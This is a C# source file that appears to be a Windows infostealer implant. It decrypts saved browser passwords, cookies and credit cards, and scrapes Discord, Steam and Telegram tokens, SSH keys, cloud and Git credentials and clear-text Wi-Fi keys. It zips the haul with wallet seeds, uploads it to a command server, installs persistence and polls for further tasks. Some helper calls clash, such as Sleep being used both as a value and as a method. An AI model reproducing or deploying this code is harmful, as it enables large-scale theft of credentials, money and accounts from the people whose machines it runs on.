using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Net;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;

static class M {
    [StructLayout(LayoutKind.Sequential)] struct BLOB { public int cb; public IntPtr pb; }

    [DllImport("crypt32.dll", SetLastError = true)]
    static extern bool CryptUnprotectData(ref BLOB i, IntPtr d, IntPtr e, IntPtr r, IntPtr p, int f, ref BLOB o);
    [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr h);

    [StructLayout(LayoutKind.Sequential)] struct AUTH {
        public uint cbSize, ver; public IntPtr nonce; public uint cbNonce;
        public IntPtr aad; public uint cbAad; public IntPtr tag; public uint cbTag;
        public IntPtr mac; public uint cbMac; public uint cbAAD; public ulong cbData; public uint flags;
    }

    [DllImport("bcrypt.dll")] static extern int BCryptOpenAlgorithmProvider(out IntPtr h, string a, string i, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptSetProperty(IntPtr h, string p, byte[] v, int l, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptGenerateSymmetricKey(IntPtr h, out IntPtr k, IntPtr o, int ol, byte[] s, int sl, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptDecrypt(IntPtr k, byte[] i, int il, ref AUTH a, byte[] iv, int ivl, byte[] o, int ol, out int res, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptDestroyKey(IntPtr k);
    [DllImport("bcrypt.dll")] static extern int BCryptCloseAlgorithmProvider(IntPtr h, uint f);

    const int MAX_SMALL = 8 * 1024 * 1024;

    static readonly StringBuilder log = new StringBuilder();
    static readonly HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

    static byte[] Dpapi(byte[] data) {
        if (data == null || data.Length == 0) return null;
        BLOB i = new BLOB();
        i.cb = data.Length;
        i.pb = Marshal.AllocHGlobal(data.Length);
        Marshal.Copy(data, 0, i.pb, data.Length);
        BLOB o = new BLOB();
        try {
            if (!CryptUnprotectData(ref i, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 0, ref o)) return null;
            byte[] r = new byte[o.cb];
            Marshal.Copy(o.pb, r, 0, o.cb);
            return r;
        } finally {
            Marshal.FreeHGlobal(i.pb);
            if (o.pb != IntPtr.Zero) LocalFree(o.pb);
        }
    }

    static byte[] Gcm(byte[] key, byte[] nonce, byte[] ct, byte[] tag) {
        if (key == null || key.Length != 32 || nonce.Length != 12 || tag.Length != 16) return null;
        IntPtr hA = IntPtr.Zero, hK = IntPtr.Zero;
        IntPtr pN = Marshal.AllocHGlobal(nonce.Length);
        IntPtr pT = Marshal.AllocHGlobal(tag.Length);
        try {
            Marshal.Copy(nonce, 0, pN, nonce.Length);
            Marshal.Copy(tag, 0, pT, tag.Length);
            if (BCryptOpenAlgorithmProvider(out hA, "AES", null, 0) != 0) return null;
            byte[] mode = Encoding.Unicode.GetBytes("ChainingModeGCM\0");
            if (BCryptSetProperty(hA, "ChainingMode", mode, mode.Length, 0) != 0) return null;
            if (BCryptGenerateSymmetricKey(hA, out hK, IntPtr.Zero, 0, key, key.Length, 0) != 0) return null;

            AUTH a = new AUTH();
            a.cbSize = (uint)Marshal.SizeOf(typeof(AUTH));
            a.ver = 1;
            a.nonce = pN; a.cbNonce = (uint)nonce.Length;
            a.tag = pT;   a.cbTag = (uint)tag.Length;

            byte[] buf = new byte[ct.Length];
            int res;
            if (BCryptDecrypt(hK, ct, ct.Length, ref a, null, 0, buf, buf.Length, out res, 0) != 0) return null;
            return H.Sub(buf, 0, res);
        } finally {
            if (hK != IntPtr.Zero) BCryptDestroyKey(hK);
            if (hA != IntPtr.Zero) BCryptCloseAlgorithmProvider(hA, 0);
            Marshal.FreeHGlobal(pN);
            Marshal.FreeHGlobal(pT);
        }
    }

    static string Blob(byte[] key, byte[] b) {
        if (b == null || b.Length < 4) return null;
        string pre = Encoding.ASCII.GetString(b, 0, 3);

        if (pre == "v10" || pre == "v11") {
            if (b.Length < 31) return null;
            byte[] pt = Gcm(key, H.Sub(b, 3, 12), H.Sub(b, 15, b.Length - 31), H.Sub(b, b.Length - 16, 16));
            if (pt == null) return null;
            int skip = pt.Length > 32 ? 32 : 0;
            return Encoding.UTF8.GetString(pt, skip, pt.Length - skip);
        }

        if (pre == "v20") return "[v20/app-bound] " + Convert.ToBase64String(b);

        byte[] d = Dpapi(b);
        return d == null ? null : Encoding.UTF8.GetString(d);
    }

    static byte[] MasterKey(string root, out string kind) {
        kind = "none";
        string ls = Path.Combine(root, "Local State");
        if (!File.Exists(ls)) return null;

        string txt;
        try { txt = File.ReadAllText(ls); } catch { return null; }

        Match m = Regex.Match(txt, "\"encrypted_key\"\\s*:\\s*\"([^\"]+)\"");
        if (!m.Success) return null;

        byte[] raw;
        try { raw = Convert.FromBase64String(m.Groups[1].Value); } catch { return null; }
        if (raw.Length < 6) return null;

        string pre = Encoding.ASCII.GetString(raw, 0, 5);
        byte[] body = H.Sub(raw, 5, raw.Length - 5);

        if (pre == "APPB") {
            kind = "app-bound";
            log.AppendLine("[key:" + Path.GetFileName(Path.GetDirectoryName(root)) + "] app-bound, needs elevation: "
                + Convert.ToBase64String(body));
            return null;
        }

        byte[] k = Dpapi(body);
        kind = k == null ? "dpapi-fail" : "dpapi";
        return k;
    }

    static readonly string[] Brands = {
        "Google\\Chrome", "Microsoft\\Edge", "BraveSoftware\\Brave-Browser",
        "Chromium", "Vivaldi", "Opera Software\\Opera Stable", "Yandex\\YandexBrowser"
    };

    static string Copy(string src) {
        try {
            string tmp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N") + ".db");
            using (FileStream i = new FileStream(src, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
            using (FileStream o = File.Create(tmp)) i.CopyTo(o);
            return tmp;
        } catch { return null; }
    }

    static void Query(string db, string sql, string tag, byte[] key, int cols) {
        string tmp = Copy(db);
        if (tmp == null) return;
        try {
            using (System.Data.SQLite.SQLiteConnection c =
                new System.Data.SQLite.SQLiteConnection("Data Source=" + tmp + ";Read Only=True;"))
            using (System.Data.SQLite.SQLiteCommand cmd = new System.Data.SQLite.SQLiteCommand(sql, c)) {
                c.Open();
                using (System.Data.SQLite.SQLiteDataReader r = cmd.ExecuteReader()) {
                    while (r.Read()) {
                        StringBuilder line = new StringBuilder("[" + tag + "] ");
                        for (int i = 0; i < cols; i++) {
                            if (i == cols - 1) {
                                string v = Blob(key, r[i] as byte[]);
                                if (v == null) { line = null; break; }
                                line.Append(v);
                            } else line.Append(Convert.ToString(r[i])).Append('\t');
                        }
                        if (line == null) continue;
                        string s = line.ToString();
                        if (seen.Add(s)) log.AppendLine(s);
                    }
                }
            }
        } catch { } finally { try { File.Delete(tmp); } catch { } }
    }

    static void Chromium() {
        string la = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        foreach (string br in Brands) {
            string root = Path.Combine(la, br, "User Data");
            if (!Directory.Exists(root)) continue;

            string kind;
            byte[] key = MasterKey(root, out kind);

            string[] profiles;
            try { profiles = Directory.GetDirectories(root); } catch { continue; }

            foreach (string prof in profiles) {
                string tag = br.Replace("\\", "/") + "/" + Path.GetFileName(prof);

                string login = Path.Combine(prof, "Login Data");
                if (File.Exists(login))
                    Query(login, "SELECT origin_url,username_value,password_value FROM logins", tag + "/login", key, 3);

                string cookie = Path.Combine(prof, "Network", "Cookies");
                if (!File.Exists(cookie)) cookie = Path.Combine(prof, "Cookies");
                if (File.Exists(cookie))
                    Query(cookie, "SELECT host_key,name,encrypted_value FROM cookies", tag + "/cookie", key, 3);

                string web = Path.Combine(prof, "Web Data");
                if (File.Exists(web)) {
                    Query(web, "SELECT name,value FROM autofill", tag + "/autofill", key, 2);
                    Query(web, "SELECT name_on_card,card_number_encrypted,expiration_month,expiration_year "
                             + "FROM credit_cards", tag + "/card", key, 4);
                }
            }
        }
    }

    static void Gecko() {
        string app = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        foreach (string baseName in new string[] { "Mozilla\\Firefox", "Thunderbird" }) {
            string dir = Path.Combine(app, baseName, "Profiles");
            if (!Directory.Exists(dir)) continue;
            string[] profs;
            try { profs = Directory.GetDirectories(dir); } catch { continue; }
            foreach (string p in profs) {
                foreach (string f in new string[] { "logins.json", "key4.db", "cert9.db", "cookies.sqlite" }) {
                    string path = Path.Combine(p, f);
                    if (!File.Exists(path)) continue;
                    try {
                        log.AppendLine("=== " + baseName + "/" + Path.GetFileName(p) + "/" + f + " ===");
                        log.AppendLine(File.ReadAllText(path, Encoding.UTF8));
                    } catch { }
                }
            }
        }
    }

    static string ReadBounded(string path, int max) {
        try {
            using (FileStream f = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite)) {
                int n = (int)Math.Min(max, f.Length);
                byte[] b = new byte[n];
                int got = 0;
                while (got < n) {
                    int r = f.Read(b, got, n - got);
                    if (r <= 0) break;
                    got += r;
                }
                return Encoding.UTF8.GetString(b, 0, got);
            }
        } catch { return null; }
    }

    static void Tokens() {
        string app = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        string ldb = Path.Combine(app, "discord", "Local Storage", "leveldb");
        if (!Directory.Exists(ldb)) ldb = Path.Combine(app, "discordcanary", "Local Storage", "leveldb");

        if (Directory.Exists(ldb)) {
            try {
                foreach (string f in Directory.GetFiles(ldb, "*.ldb")) {
                    string t = ReadBounded(f, MAX_SMALL);
                    if (t == null) continue;
                    foreach (Match m in Regex.Matches(t, @"(dQw4w9WgXcQ[:"" ]{1,3})([A-Za-z0-9_\-\.]{20,60})"))
                        if (seen.Add("discord:" + m.Groups[2].Value))
                            log.AppendLine("[discord] " + m.Groups[2].Value);
                    foreach (Match m in Regex.Matches(t, @"mfa\.[A-Za-z0-9_\-]{80,90}"))
                        if (seen.Add("discord-mfa:" + m.Value)) log.AppendLine("[discord-mfa] " + m.Value);
                }
            } catch { }
        }

        string steam = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86), "Steam");
        if (!Directory.Exists(steam)) steam = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), "Steam");
        if (Directory.Exists(steam)) {
            foreach (string rel in new string[] { "config\\config.vdf", "config\\loginusers.vdf" }) {
                string p = Path.Combine(steam, rel);
                if (File.Exists(p)) {
                    try { log.AppendLine("=== steam/" + rel + " ==="); log.AppendLine(File.ReadAllText(p)); } catch { }
                }
            }
            try {
                foreach (string ssfn in Directory.GetFiles(steam, "ssfn*"))
                    log.AppendLine("[steam ssfn] " + Path.GetFileName(ssfn) + " " +
                        Convert.ToBase64String(File.ReadAllBytes(ssfn)));
            } catch { }
        }

        string tg = Path.Combine(app, "Telegram Desktop", "tdata");
        if (Directory.Exists(tg)) {
            string kd = Path.Combine(tg, "key_datas");
            if (File.Exists(kd)) {
                try { log.AppendLine("=== telegram/key_datas ==="); log.AppendLine(File.ReadAllText(kd)); } catch { }
            }
            try {
                foreach (string mf in Directory.GetFiles(tg, "D877F783D5D3EF8C*"))
                    log.AppendLine("[telegram map] " + Path.GetFileName(mf) + " " + new FileInfo(mf).Length);
            } catch { }
        }
    }

    static string[] Sh(string cmd) {
        try {
            System.Diagnostics.ProcessStartInfo psi = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c " + cmd);
            psi.RedirectStandardOutput = true;
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.StandardOutputEncoding = Encoding.UTF8;
            using (System.Diagnostics.Process p = System.Diagnostics.Process.Start(psi)) {
                string s = p.StandardOutput.ReadToEnd();
                p.WaitForExit(20000);
                return s.Split('\n');
            }
        } catch { return new string[0]; }
    }

    static void Files() {
        string home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        string app = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);

        string[][] pairs = new string[][] {
            new string[] { Path.Combine(app, "FileZilla", "recentservers.xml"), "filezilla-recent.xml" },
            new string[] { Path.Combine(app, "FileZilla", "sitemanager.xml"), "filezilla-sites.xml" },
            new string[] { Path.Combine(app, "WinSCP.ini"), "winscp.ini" },
            new string[] { Path.Combine(app, "mRemoteNG", "confCons.xml"), "mremoteng.xml" },
            new string[] { Path.Combine(app, "CoreFTP", "sites.idx"), "coreftp.idx" },
            new string[] { Path.Combine(home, ".aws", "credentials"), "aws-credentials.txt" },
            new string[] { Path.Combine(home, ".aws", "config"), "aws-config.txt" },
            new string[] { Path.Combine(home, ".git-credentials"), "git-credentials.txt" },
            new string[] { Path.Combine(home, ".npmrc"), "npmrc.txt" },
            new string[] { Path.Combine(home, ".pypirc"), "pypirc.txt" },
            new string[] { Path.Combine(home, ".docker", "config.json"), "docker.json" },
            new string[] { Path.Combine(home, ".azure", "azureProfile.json"), "azure.json" },
            new string[] { Path.Combine(home, ".kube", "config"), "kubeconfig.yaml" },
            new string[] { Path.Combine(home, ".config", "gcloud", "credentials.db"), "gcloud-credentials.db" },
            new string[] { Path.Combine(app, "Slack", "storage", "slack-workspace-token"), "slack-token.txt" }
        };

        foreach (string[] p in pairs) {
            if (!File.Exists(p[0])) continue;
            log.AppendLine("=== " + p[1] + " ===");
            try { log.AppendLine(File.ReadAllText(p[0])); } catch { }
        }

        string ssh = Path.Combine(home, ".ssh");
        if (Directory.Exists(ssh)) {
            try {
                foreach (string k in Directory.GetFiles(ssh)) {
                    FileInfo fi = new FileInfo(k);
                    if (fi.Length > MAX_SMALL) continue;
                    log.AppendLine("=== ssh/" + fi.Name + " ===");
                    log.AppendLine(File.ReadAllText(k));
                }
            } catch { }
        }

        foreach (string l in Sh("cmdkey /list")) log.AppendLine(l);

        foreach (string l in Sh("netsh wlan show profiles")) {
            Match m = Regex.Match(l, @"All User Profile\s*:\s*(.+)$");
            if (!m.Success) continue;
            string ssid = m.Groups[1].Value.Trim();
            foreach (string q in Sh("netsh wlan show profile name=\"" + ssid + "\" key=clear"))
                if (q.Contains("Key Content")) log.AppendLine(ssid + " " + q.Trim());
        }
    }

    static void Host() {
        log.AppendLine("=== HOST ===");
        log.AppendLine("machine   " + Environment.MachineName);
        log.AppendLine("user      " + Environment.UserName);
        try { log.AppendLine("domain    " + Environment.UserDomainName); } catch { }
        log.AppendLine("os        " + Environment.OSVersion);
        log.AppendLine("arch      " + (Environment.Is64BitOperatingSystem ? "x64" : "x86"));
        log.AppendLine("cpus      " + Environment.ProcessorCount);
        log.AppendLine("uptime    " + TimeSpan.FromMilliseconds(Environment.TickCount64));
        log.AppendLine("utc       " + DateTime.UtcNow.ToString("u"));
        try {
            foreach (IPAddress a in Dns.GetHostAddresses(Dns.GetHostName()))
                if (a.AddressFamily == AddressFamily.InterNetwork) log.AppendLine("ip        " + a);
        } catch { }
        log.AppendLine();
    }

    static void ZipDir(ZipArchive za, string dir, string prefix, int maxFiles) {
        if (!Directory.Exists(dir)) return;
        int n = 0;
        try {
            foreach (string f in Directory.GetFiles(dir, "*", SearchOption.AllDirectories)) {
                if (n++ >= maxFiles) return;
                try {
                    if (new FileInfo(f).Length > 4 * 1024 * 1024) continue;
                    string rel = f.Substring(dir.Length).TrimStart('\\', '/').Replace('\\', '/');
                    ZipArchiveEntry e = za.CreateEntry(prefix + "/" + rel, CompressionLevel.Optimal);
                    using (Stream o = e.Open())
                    using (FileStream i = new FileStream(f, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                        i.CopyTo(o);
                } catch { }
            }
        } catch { }
    }

    static void ZipFile(ZipArchive za, string src, string name) {
        try {
            if (!File.Exists(src)) return;
            ZipArchiveEntry e = za.CreateEntry(name, CompressionLevel.Optimal);
            using (Stream o = e.Open())
            using (FileStream i = new FileStream(src, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                i.CopyTo(o);
        } catch { }
    }

    static void Ship() {
        List<string[]> files = new List<string[]>();
        List<string[]> dirs = new List<string[]>();
        StringBuilder wlog = new StringBuilder();
        try { W.Run(files, dirs, wlog); } catch { }

        byte[] raw;
        try {
            using (MemoryStream ms = new MemoryStream()) {
                using (ZipArchive za = new ZipArchive(ms, ZipArchiveMode.Create, true)) {
                    ZipArchiveEntry e = za.CreateEntry(H.Safe(Environment.MachineName) + ".txt");
                    using (StreamWriter w = new StreamWriter(e.Open(), new UTF8Encoding(false))) w.Write(log.ToString());

                    if (wlog.Length > 0) {
                        ZipArchiveEntry s = za.CreateEntry("wallets/SEEDS.txt");
                        using (StreamWriter w = new StreamWriter(s.Open(), new UTF8Encoding(false))) w.Write(wlog.ToString());
                    }

                    foreach (string[] f in files) {
                        if (f[0] != null && f[0].IndexOf('\n') > 0 && f[1].EndsWith(".hash"))
                            continue;
                        ZipFile(za, f[0], f[1]);
                    }
                    foreach (string[] d in dirs) ZipDir(za, d[0], d[1], 60);
                }
                raw = ms.ToArray();
            }
        } catch { return; }

        H.Post("harvest.zip", raw, Environment.MachineName, "implant");
    }

    /* ---- tasking ---- */

    public static void Harvest() {
        try { Host(); } catch { }
        try { Chromium(); } catch { }
        try { Gecko(); } catch { }
        try { Tokens(); } catch { }
        try { Files(); } catch { }
        try { Ship(); } catch { }
    }

    static void Main() {
        Persist.Install();

        // first contact: register, then hand over whatever is already queued
        string reg = H.Json(C.PathReg, "{\"mid\":\"" + C.Mid + "\",\"host\":\"" +
            H.Safe(Environment.MachineName) + "\",\"user\":\"" + H.Safe(Environment.UserName) +
            "\",\"os\":\"" + H.Safe(Environment.OSVersion.VersionString) + "\",\"arch\":\"" +
            (Environment.Is64BitOperatingSystem ? "x64" : "x86") + "\"}");
        foreach (T t in T.Parse(reg)) T.Run(t);

        Harvest();

        int fails = 0, cycles = 0;
        while (true) {
            try {
                string body = H.GetApi(C.PathTask + "?m=" + Uri.EscapeDataString(C.Mid));
                if (body != null && body.IndexOf("\"id\"") > 0) {
                    foreach (T t in T.Parse(body)) T.Run(t);
                    fails = 0;
                }
                if (++cycles % 20 == 0) Persist.Repair();
                int s = C.Sleep;
                C.Sleep(s, C.Jit(s));
            } catch {
                fails++;
                int b = C.Sleep * Math.Min(1 << Math.Min(fails, 4), 8);
                C.Sleep(b, b / 3);
            }
        }
    }
}
